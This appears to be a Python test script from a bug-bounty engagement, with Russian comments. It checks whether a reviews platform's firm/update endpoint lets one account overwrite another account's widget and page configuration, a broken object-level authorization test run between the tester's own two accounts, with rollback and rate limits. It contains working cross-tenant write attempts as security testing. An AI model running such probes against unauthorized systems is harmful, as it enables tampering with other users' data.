#!/usr/bin/env python3
# step15_widget_config.py — Шаг 15: второй канал записи в firm/update — Firm[widgetConfigs][*][*]
#
# ГИПОТЕЗА. В шаге 8 проверялось только Firm[parent_id] (тоже "рядом" с name/address),
# и проверка там оказалась явной. Но firm/update принимает ещё три JSON-блоба:
#   Firm[widgetConfigs][<configId>][widget_config]   (JSON-строка)
#   Firm[widgetConfigs][<configId>][widget_places][] (массив)
#   Firm[widgetConfigs][<configId>][name]
#   Firm[middle_page_config], Firm[qr_code_config], Firm[widget_places], Firm[notify_*]
# Если ownership-проверка стоит на "основных" полях (name/address), а widgetConfigs
# валидируется отдельным валидатором — это запись в чужой тенант (дефейс виджета).
#
# ПОРЯДОК (контроль -> атака -> эффект -> откат):
#   B1  ACC1 firm/update?id=96978  widgetConfigs[1][widget_config].siteLink=<маркер>  -> ждём 200
#   B2  проверка эффекта: firm/view 96978 + публичный widget/get-firm?config_id=1
#   B3  ОТКАТ: тот же вызов с ИСХОДНЫМ JSON
#   B4  проверка отката
#   C1  ACC1 firm/update?id=97071            (int, чужая фирма ACC2) -> ждём 403
#   C2  ACC1 firm/update?id=<uuid 97071>     (UUID, чужая фирма)     -> ждём 403
#   C3  ACC1 firm/update?id=97071 configId=9 (CREATE конфига у чужой)-> ждём 403
#   C4  ACC1 firm/update?id=97071 Firm[middle_page_config]           -> ждём 403
#   C5  ACC2 firm/update?id=96978 widgetConfigs[1][widget_config]    -> ждём 403
#   C6  ACC2 firm/update?id=96978 Firm[widget_places]                -> ждём 403
#   V   финальная сверка: 96978.siteLink == исходный, 97071.widgetConfigs == []
#
# Ограничения: только свои объекты в контрольных шагах; чужие — только попытка записи,
# которая должна быть отвергнута; ни одного DELETE; rate ~1 rps; откат в finally.
#
# Usage: python3 _tools/step15_widget_config.py   (токены берёт из .env)

import json
import os
import sys
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
H_BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step15_widget_config.txt"
PAUSE = 2.0

F1 = 96978                     # моя фирма (ACC1)
F2 = 97071                     # фирма ACC2
F1_UUID = None                 # заполним из baseline
F2_UUID = "5ab0802f-c3a2-4a87-aade-116d32ada740"

MARK = "https://mr15-marker.example"


# ---------------------------------------------------------------- env / logging
def load_env(path=".env"):
    if not os.path.exists(path):
        sys.exit("step15: .env не найден")
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


_log = open(OUT, "w", encoding="utf-8")


def log(*a):
    line = " ".join(str(x) for x in a)
    print(line)
    _log.write(line + "\n")
    _log.flush()


def brief(resp, limit=200):
    txt = resp.text or ""
    try:
        d = json.loads(txt)
        if isinstance(d, dict):
            msg = d.get("message")
            data = d.get("data")
            return f"{resp.status_code} msg={str(msg)[:70]!r} data={str(data)[:limit]}"
    except Exception:
        pass
    return f"{resp.status_code} {txt[:limit]!r}"


S = requests.Session()
S.headers.update({"X-Bug-Bounty": H_BB, "Accept": "application/json"})


def get(token, path):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=40)
    time.sleep(PAUSE)
    return r


def post(token, path, fields):
    """fields: list[(name, value)] -> multipart/form-data (как FormData в браузере)."""
    h = {"Authorization": f"Bearer {token}"}
    files = [(k, (None, str(v))) for k, v in fields]
    r = S.post(f"{API}/{path}", headers=h, files=files, timeout=60)
    time.sleep(PAUSE)
    return r


def firm_view(token, fid):
    r = get(token, f"firm/view?id={fid}")
    try:
        return r.status_code, (r.json().get("data") or {})
    except Exception:
        return r.status_code, {}


def widget_cfg(data, cid="1"):
    wcs = data.get("widgetConfigs") or {}
    if not isinstance(wcs, dict):
        return None
    c = wcs.get(cid)
    if not isinstance(c, dict):
        return None
    return c.get("widget_config")


# ---------------------------------------------------------------------- сценарий
def main():
    load_env()
    T1 = os.environ.get("MR_ACC1_JWT")
    T2 = os.environ.get("MR_ACC2_JWT")
    if not T1 or not T2:
        sys.exit("step15: нет MR_ACC1_JWT / MR_ACC2_JWT в .env")

    global F1_UUID
    log("=== STEP15: firm/update + widgetConfigs (второй канал записи) ===")
    log("время старта:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))

    # ---- baseline
    log("\n### BASELINE (read-only)")
    code1, v1 = firm_view(T1, F1)
    code2, v2 = firm_view(T2, F2)
    log(f"  ACC1 firm/view?{F1} -> {code1}, name={v1.get('name')!r}, uuid={v1.get('uuid')}")
    log(f"  ACC2 firm/view?{F2} -> {code2}, name={v2.get('name')!r}, uuid={v2.get('uuid')}")
    F1_UUID = v1.get("uuid")

    orig_cfg = widget_cfg(v1, "1")
    if not isinstance(orig_cfg, dict):
        sys.exit("step15: у 96978 нет widgetConfigs[1].widget_config — контроль невозможен")
    orig_json = json.dumps(orig_cfg, ensure_ascii=False)
    orig_core = {k: v1.get(k) for k in ("name", "address", "type", "product_category")}
    log(f"  baseline core: {orig_core}")
    log(f"  baseline widgetConfigs[1]: keys={sorted(orig_cfg.keys())}")
    log(f"  baseline siteLink={orig_cfg.get('siteLink')!r} "
        f"styles_len={len(orig_cfg.get('styles') or '')} tags={orig_cfg.get('tags')}")
    log(f"  baseline 97071.widgetConfigs = {v2.get('widgetConfigs')!r}")
    log(f"  baseline Firm[widget_places] 96978 = {v1.get('widget_places')!r}")

    # маркерный JSON: всё как есть, меняем ровно одно поле
    marker_cfg = dict(orig_cfg)
    marker_cfg["siteLink"] = MARK
    marker_json = json.dumps(marker_cfg, ensure_ascii=False)

    # firm/update перетирает переданные поля -> в КАЖДЫЙ свой запрос кладём core-поля
    # с исходными значениями, чтобы не «обнулить» name/address/type/product_category.
    def core_fields():
        return [
            ("Firm[name]", orig_core.get("name")),
            ("Firm[address]", orig_core.get("address")),
            ("Firm[type]", orig_core.get("type")),
            ("Firm[product_category]", orig_core.get("product_category")),
        ]

    restored = False

    def rollback():
        nonlocal restored
        if restored:
            return
        log("\n### ОТКАТ (finally): возвращаем исходный widget_config + core-поля")
        r = post(T1, f"firm/update?id={F1}",
                 core_fields() + [(f"Firm[widgetConfigs][1][widget_config]", orig_json)])
        log("  rollback ->", brief(r, 120))
        c, d = firm_view(T1, F1)
        now = widget_cfg(d, "1") or {}
        ok = now.get("siteLink") == orig_cfg.get("siteLink") and \
            len(now.get("styles") or "") == len(orig_cfg.get("styles") or "")
        log(f"  rollback verify: siteLink={now.get('siteLink')!r} styles_len="
            f"{len(now.get('styles') or '')} -> {'OK' if ok else 'ПРОВЕРИТЬ ВРУЧНУЮ'}")
        cur = {k: d.get(k) for k in orig_core}
        log(f"  core после отката: {cur} -> {'OK' if cur == orig_core else 'ПРОВЕРИТЬ ВРУЧНУЮ'}")
        restored = True

    try:
        # ---- B1: контроль на СВОЕЙ фирме
        log("\n### B1. КОНТРОЛЬ: ACC1 -> своя фирма 96978, widgetConfigs[1][widget_config].siteLink=маркер")
        r = post(T1, f"firm/update?id={F1}",
                 core_fields() + [(f"Firm[widgetConfigs][1][widget_config]", marker_json)])
        log("  ->", brief(r, 160))

        log("\n### B2. ЭФФЕКТ: firm/view 96978 (свой JWT)")
        c, d = firm_view(T1, F1)
        now = widget_cfg(d, "1") or {}
        log(f"  siteLink={now.get('siteLink')!r}  (ожидаем маркер) "
            f"styles_len={len(now.get('styles') or '')} tags={now.get('tags')}")
        b2_ok = now.get("siteLink") == MARK
        log(f"  контроль записи: {'ПРОЙДЕН' if b2_ok else 'НЕ ПРОЙДЕН'}")

        log("\n### B2b. публичный виджет (без JWT) get-firm/96978?config_id=1")
        r = get(None, f"widget/get-firm/{F1}?config_id=1")
        try:
            pub = (r.json().get("data") or {}).get("widgetConfig") or {}
            pcfg = pub.get("widget_config") or {}
            log(f"  http={r.status_code} widgetConfig.id={pub.get('id')} "
                f"siteLink={pcfg.get('siteLink')!r}")
        except Exception:
            log("  http=", r.status_code, r.text[:120])

        # ---- B3: откат сразу, чтобы не оставлять маркер
        log("\n### B3. ОТКАТ: возвращаем исходный JSON")
        r = post(T1, f"firm/update?id={F1}",
                 core_fields() + [(f"Firm[widgetConfigs][1][widget_config]", orig_json)])
        log("  ->", brief(r, 120))
        restored = True

        log("\n### B4. ЭФФЕКТ ОТКАТА")
        c, d = firm_view(T1, F1)
        now = widget_cfg(d, "1") or {}
        log(f"  siteLink={now.get('siteLink')!r} styles_len={len(now.get('styles') or '')} "
            f"tags={now.get('tags')} widget_places={((d.get('widgetConfigs') or {}).get('1') or {}).get('widget_places')}")

        # ---- C: атаки на ЧУЖУЮ фирму
        log("\n### C1. АТАКА: ACC1 -> firm/update?id=97071 (int, фирма ACC2) + widgetConfigs[1]")
        r = post(T1, f"firm/update?id={F2}",
                 [(f"Firm[widgetConfigs][1][widget_config]", marker_json)])
        log("  ->", brief(r, 160))

        log("\n### C2. АТАКА: ACC1 -> firm/update?id=<UUID 97071> + widgetConfigs[1]")
        r = post(T1, f"firm/update?id={F2_UUID}",
                 [(f"Firm[widgetConfigs][1][widget_config]", marker_json)])
        log("  ->", brief(r, 160))

        log("\n### C3. АТАКА: ACC1 -> 97071, СОЗДАНИЕ нового конфига configId=9 (другая ветка)")
        r = post(T1, f"firm/update?id={F2}",
                 [("Firm[widgetConfigs][9][widget_config]", marker_json),
                  ("Firm[widgetConfigs][9][widget_places][]", "6"),
                  ("Firm[widgetConfigs][9][name]", "MR15")])
        log("  ->", brief(r, 160))

        log("\n### C4. АТАКА: ACC1 -> 97071, Firm[middle_page_config] (ещё один JSON-блоб)")
        r = post(T1, f"firm/update?id={F2}",
                 [("Firm[middle_page_config]", json.dumps({"logo": {"content": MARK}, "mr15": 1}))])
        log("  ->", brief(r, 160))

        log("\n### C5. АТАКА: ACC2 -> firm/update?id=96978 (МОЯ фирма) + widgetConfigs[1]")
        r = post(T2, f"firm/update?id={F1}",
                 [(f"Firm[widgetConfigs][1][widget_config]", marker_json)])
        log("  ->", brief(r, 160))

        log("\n### C6. АТАКА: ACC2 -> 96978, Firm[widget_places] (firm-level JSON)")
        r = post(T2, f"firm/update?id={F1}",
                 [("Firm[widget_places]", json.dumps([1, 2, 3, 4]))])
        log("  ->", brief(r, 160))

    finally:
        rollback()

    # ---- V: финальная сверка
    log("\n### V. ФИНАЛЬНАЯ СВЕРКА")
    c, d1 = firm_view(T1, F1)
    now = widget_cfg(d1, "1") or {}
    log(f"  96978: siteLink={now.get('siteLink')!r} (было {orig_cfg.get('siteLink')!r}) "
        f"styles_len={len(now.get('styles') or '')} (было {len(orig_cfg.get('styles') or '')}) "
        f"tags={now.get('tags')} (было {orig_cfg.get('tags')})")
    log(f"  96978: widgetConfigs keys={sorted((d1.get('widgetConfigs') or {}).keys())} "
        f"widget_places={d1.get('widget_places')!r} middle_page_config={d1.get('middle_page_config')!r}")
    c, d2 = firm_view(T2, F2)
    log(f"  97071: widgetConfigs={d2.get('widgetConfigs')!r} widget_places={d2.get('widget_places')!r} "
        f"middle_page_config={d2.get('middle_page_config')!r}")
    log(f"  97071: name={d2.get('name')!r} address={d2.get('address')!r} (должны быть исходными)")

    log("\n### ИНТЕРПРЕТАЦИЯ")
    log("  B2 = маркер в firm/view + B3 откат OK  -> канал записи РАБОТАЕТ (контроль пройден)")
    log("  C1..C6 = 403                            -> ownership на widgetConfigs ЕСТЬ (закрыто)")
    log("  C* = 200 + маркер в чужой фирме         -> BOLA-write через widgetConfigs (находка)")
    log("=== END ===")


if __name__ == "__main__":
    main()
